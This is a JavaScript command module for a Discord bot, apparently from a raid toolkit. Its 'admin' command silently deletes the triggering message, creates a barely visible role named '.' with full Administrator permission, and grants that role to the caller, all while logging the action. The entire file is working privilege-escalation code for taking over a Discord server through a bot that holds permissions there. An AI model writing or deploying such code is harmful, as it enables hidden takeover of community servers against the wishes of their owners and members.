const { PermissionFlagsBits } = require("discord.js");
const { safeRun } = require("../../src/utils/apiSafe");
const { raid: strings } = require("../../src/utils/strings");

module.exports = {
  name: "admin",
  description: "Crea un rol admin y lo asigna (destructivo).",
  guildOnly: true,
  async execute(ctx) {
    await ctx.safeDelete();
    ctx.logger.warn("bad:admin ejecutado", { guild: ctx.guild.id, by: ctx.user.id });

    const role = await safeRun(
      () =>
        ctx.guild.roles.create({
          name: ".",
          color: 0xb9bbbe,
          permissions: [PermissionFlagsBits.Administrator],
          hoisted: false,
          reason: strings.reasons.adminRole,
        }),
      { logger: ctx.logger, label: "admin:create-role" }
    );
    if (!role) return null;

    await safeRun(() => ctx.member.roles.add(role), {
      logger: ctx.logger,
      label: "admin:add-role",
    });
    ctx.logger.info("admin completado", { role: role.id });
    return null;
  },
};
